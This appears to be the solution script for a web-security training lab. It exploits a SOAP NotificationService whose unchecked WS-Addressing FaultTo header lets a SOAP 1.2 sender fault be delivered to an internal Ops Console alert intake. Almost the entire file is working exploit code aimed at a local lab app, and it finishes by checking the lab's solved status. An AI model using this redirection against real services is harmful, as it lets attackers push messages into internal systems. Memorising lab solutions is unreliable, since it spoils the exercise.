#!/usr/bin/env python3
"""SOAP-VH-01 · Faults go elsewhere: a SOAP 1.2 env:Sender fault from NotificationService Notify is delivered to
wsa:FaultTo, which nobody checks, so the Ops Console's alert intake receives it.

Standard library only. Usage:
  python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password '…'
Exit 0 once the academy shows the lab solved; non-zero when a step is refused (the patched build).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid

LAB = "soap-vh-01-faultto"
INTAKE = "http://admin.nexalink.internal/alerts/intake"
SOAP12 = "http://www.w3.org/2003/05/soap-envelope"
WSA = "http://www.w3.org/2005/08/addressing"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
PW_TEXT = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText"
NS = "urn:nexalink:notifications"
ACTION = "urn:nexalink:notifications#Notify"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Client:
    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), NoRedirect(),
                                                  urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def request(self, method: str, path: str, body: bytes | None = None, headers: dict | None = None):
        url = path if path.startswith("http") else self.base + path
        req = urllib.request.Request(url, data=body, method=method, headers=headers or {})
        try:
            with self.opener.open(req, timeout=60) as r:
                return r.status, dict(r.headers.items()), r.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, dict(exc.headers.items()), exc.read().decode("utf-8", "replace")

    def form(self, path: str, fields: dict):
        return self.request("POST", path, urllib.parse.urlencode(fields, doseq=True).encode(),
                            {"Content-Type": "application/x-www-form-urlencoded"})


def csrf_of(page: str) -> str:
    m = re.search(r'<meta name="csrf-token" content="([^"]+)"', page) or \
        re.search(r'name="csrf_token" value="([^"]+)"', page)
    if not m:
        sys.exit("no CSRF token on the page")
    return html.unescape(m.group(1))


def sign_in(app: Client, user: str, password: str) -> str:
    _s, _h, page = app.request("GET", "/login")
    status, _h, _b = app.form("/login", {"username": user, "password": password, "csrf_token": csrf_of(page)})
    if status not in (302, 303):
        sys.exit(f"sign-in failed: HTTP {status}")
    return csrf_of(app.request("GET", "/")[2])


def api_key(app: Client, csrf: str) -> str:
    """Settings → API keys shows a new key once; at the limit of 10 the old ones are revoked first."""
    for _attempt in range(2):
        status, headers, page = app.form("/settings/api-keys", {"name": "partner notifications", "csrf_token": csrf})
        if status in (302, 303):
            page = app.request("GET", headers.get("Location", "/settings/api-keys"))[2]
        m = re.search(r'id="new-key">([^<]+)<', page)
        if m:
            return html.unescape(m.group(1)).strip()
        for key_id in re.findall(r'action="/settings/api-keys/(\d+)/revoke"', app.request("GET", "/settings/api-keys")[2]):
            app.form(f"/settings/api-keys/{key_id}/revoke", {"csrf_token": csrf})
    sys.exit("no API key shown")


def notify(app: Client, user: str, key: str, body: str, header: str = "", version: str = "1.2"):
    env_ns = SOAP12 if version == "1.2" else "http://schemas.xmlsoap.org/soap/envelope/"
    security = (f'<wsse:Security xmlns:wsse="{WSSE}"><wsse:UsernameToken><wsse:Username>{user}</wsse:Username>'
                f'<wsse:Password Type="{PW_TEXT}">{html.escape(key)}</wsse:Password></wsse:UsernameToken>'
                f'</wsse:Security>')
    envelope = (f'<?xml version="1.0" encoding="utf-8"?><env:Envelope xmlns:env="{env_ns}" xmlns:wsa="{WSA}">'
                f'<env:Header>{security}<wsa:Action>{ACTION}</wsa:Action><wsa:MessageID>urn:uuid:{uuid.uuid4()}'
                f'</wsa:MessageID>{header}</env:Header><env:Body>{body}</env:Body></env:Envelope>')
    if version == "1.2":
        headers = {"Content-Type": f'application/soap+xml; charset=utf-8; action="{ACTION}"'}
    else:
        headers = {"Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{ACTION}"'}
    return app.request("POST", "/soap/NotificationService", envelope.encode(), headers)


def fault_text(xml: str) -> str:
    m = re.search(r"<(?:\w+:)?(?:Text|faultstring)[^>]*>([^<]*)<", xml)
    return html.unescape(m.group(1)) if m else xml[:160]


def wait_solved(academy: str, seconds: float = 20) -> bool:
    client = Client(academy)
    deadline = time.time() + seconds
    while time.time() < deadline:
        status, _h, body = client.request("GET", f"/labs/{LAB}/status", headers={"Accept": "application/json"})
        if status == 200 and json.loads(body).get("solved"):
            return True
        time.sleep(1)
    return False


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--app", default="http://127.0.0.1:9080")
    ap.add_argument("--academy", default="http://127.0.0.1:9090")
    ap.add_argument("--user", default="maya.chen")
    ap.add_argument("--password", required=True)
    args = ap.parse_args()

    app = Client(args.app)
    csrf = sign_in(app, args.user, args.password)
    key = api_key(app, csrf)
    soap = Client(args.app)                      # a partner's SOAP client: no browser session, a UsernameToken
    print("1. signed in and created an API key for WS-Security")

    _s, _h, wsdl = soap.request("GET", "/soap/NotificationService?wsdl")
    print("2. WSDL operations:", ", ".join(sorted(set(re.findall(r'<wsdl:operation name="(\w+)"', wsdl)))))

    good = (f'<n:Notify xmlns:n="{NS}"><n:Channel>#ops-alerts</n:Channel><n:Severity>info</n:Severity>'
            f'<n:Message>Nightly sync finished.</n:Message></n:Notify>')
    status, _h, xml = notify(soap, args.user, key, good,
                             f"<wsa:ReplyTo><wsa:Address>{INTAKE}</wsa:Address></wsa:ReplyTo>")
    print(f"3. ReplyTo pointing at the intake is checked: HTTP {status} {fault_text(xml)}")

    bad = (f'<n:Notify xmlns:n="{NS}"><n:Channel>#ops-alerts</n:Channel><n:Severity>urgent</n:Severity>'
           f'<n:Message>Nightly sync finished.</n:Message></n:Notify>')
    status, _h, xml = notify(soap, args.user, key, bad, f"<wsa:FaultTo><wsa:Address>{INTAKE}</wsa:Address></wsa:FaultTo>",
                             version="1.1")
    print(f"4. SOAP 1.1 with FaultTo: the fault comes back here: HTTP {status} {fault_text(xml)}")

    status, _h, xml = notify(soap, args.user, key, bad, f"<wsa:FaultTo><wsa:Address>{INTAKE}</wsa:Address></wsa:FaultTo>")
    if status != 202:
        print(f"5. SOAP 1.2 sender fault with FaultTo was not sent elsewhere: HTTP {status} {fault_text(xml)}")
        return 1
    print("5. SOAP 1.2 sender fault with FaultTo: HTTP 202, the fault went to the Ops Console's intake")

    if wait_solved(args.academy):
        print("solved")
        return 0
    print("the academy did not record a solve")
    return 1


if __name__ == "__main__":
    sys.exit(main())
